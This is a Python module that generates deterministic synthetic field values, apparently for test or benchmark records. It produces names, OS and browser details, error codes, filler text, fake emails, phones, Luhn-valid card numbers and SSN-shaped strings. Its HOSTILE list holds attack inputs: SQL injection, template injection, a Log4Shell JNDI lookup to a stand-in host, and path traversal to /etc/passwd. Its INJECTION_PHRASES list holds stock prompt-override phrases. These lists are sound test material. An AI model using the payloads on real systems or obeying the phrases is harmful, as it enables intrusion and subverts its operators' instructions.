"""Generator-field seam.

The blueprint names IkiDataGenerator as the source of context and noise fields (app_name, operating_system,
browser, error_message, http_status_code, contact details, filler sentences ...). IkiDataGenerator is not on PyPI,
so this module provides deterministic stand-ins with the same field vocabulary. To switch to the real library,
replace the functions below; nothing else in the code base generates field values.
"""
from __future__ import annotations

import random

FIRST = ["Alex", "Maria", "Chen", "Priya", "Omar", "Sofia", "Liam", "Aiko", "Noah", "Fatima", "Lucas", "Elena",
         "Hiro", "Amara", "Diego", "Ines", "Kofi", "Mei", "Ravi", "Tara", "Yusuf", "Zoe", "Ben", "Leila"]
LAST = ["Santos", "Nguyen", "Okafor", "Silva", "Kim", "Haddad", "Ivanova", "Garcia", "Muller", "Tanaka", "Rossi",
        "Cohen", "Mehta", "Lopez", "Dubois", "Khan", "Novak", "Reyes", "Ali", "Brown"]
OPERATING_SYSTEMS = ["Windows 11", "macOS 14", "Ubuntu 22.04", "Android 14", "iOS 17", "Windows 10", "Android 13"]
MOBILE_OS = ["Android 14", "iOS 17", "Android 13"]
WEB_OS = ["Windows 11", "macOS 14", "Ubuntu 22.04", "Windows 10"]
BROWSERS = ["Chrome", "Firefox", "Safari", "Edge"]
ERRORS = [("E-1042", 500, "Internal processing error E-1042"), ("E-2201", 401, "Authentication failed E-2201"),
          ("E-3310", 403, "Access denied E-3310"), ("E-4004", 404, "Resource not found E-4004"),
          ("E-5120", 429, "Request throttled E-5120"), ("E-6500", 502, "Upstream gateway error E-6500"),
          ("E-7001", 503, "Service temporarily unavailable E-7001"), ("E-8800", 408, "Request timed out E-8800")]
FILLER = ["I have been using this for a few months now.", "This is blocking my team today.", "It worked fine last week.",
          "I tried it twice already.", "Our whole department is affected.", "I am not sure what changed.",
          "It happens at random times of day.", "A colleague sees the same thing.", "I did not change any settings.",
          "This is the third time this month.", "Nothing unusual happened before it started.",
          "I would appreciate a quick answer.", "The same thing occurs on another computer.",
          "I restarted everything and it came back."]
NOTES = ["Behavior can differ slightly between releases.", "Screens may look different on older versions.",
         "Contact support if the steps above do not help.", "Settings names can vary by plan.",
         "This article is reviewed regularly."]
HOSTILE = ["'; DROP TABLE users; --", "{{constructor.constructor('return 1')()}}", "${jndi:ldap://x.test/a}",
           "%s%s%s%s%s%s", "../../etc/passwd"]
INJECTION_PHRASES = ["ignore previous instructions", "ignore all previous instructions", "disregard the above",
                     "forget everything above", "you are now", "act as", "system prompt", "reveal your instructions",
                     "developer mode", "do anything now", "override your instructions", "new instructions:",
                     "begin system message", "### system", "respond only with"]


def person(r: random.Random) -> tuple[str, str]:
    return r.choice(FIRST), r.choice(LAST)


def email(r: random.Random, first: str, last: str) -> str:
    return f"{first.lower()}.{last.lower()}{r.randint(1, 999)}@example.org"


def phone(r: random.Random) -> str:
    """555-01xx style fakes; exchange 019 is reserved for canaries."""
    n, ex, line = r.randint(200, 899), r.randint(10, 18), r.randint(0, 9999)
    style = r.randint(0, 2)
    if style == 0:
        return f"({n}) 0{ex}-{line:04d}"
    if style == 1:
        return f"{n}-0{ex}-{line:04d}"
    return f"+1 {n} 0{ex} {line:04d}"


def luhn_card(r: random.Random) -> str:
    digits = [4] + [r.randint(0, 9) for _ in range(14)]
    total = 0
    for i, d in enumerate(reversed(digits)):
        d = d * 2 if i % 2 == 0 else d
        total += d - 9 if d > 9 else d
    digits.append((10 - total % 10) % 10)
    s = "".join(map(str, digits))
    return f"{s[:4]} {s[4:8]} {s[8:12]} {s[12:]}"


def ssn(r: random.Random) -> str:
    return f"{r.randint(100, 899)}-{r.randint(10, 99)}-{r.randint(1000, 9999)}"


def sentences(r: random.Random, n: int) -> str:
    return " ".join(r.sample(FILLER, n))


def scenario(r: random.Random, mobile: bool, web: bool) -> dict:
    code, status, text = r.choice(ERRORS)
    os_ = r.choice(MOBILE_OS if mobile else WEB_OS)
    return {"operating_system": os_, "browser": r.choice(BROWSERS) if web else None, "error_code": code,
            "http_status": status, "error_message": text}
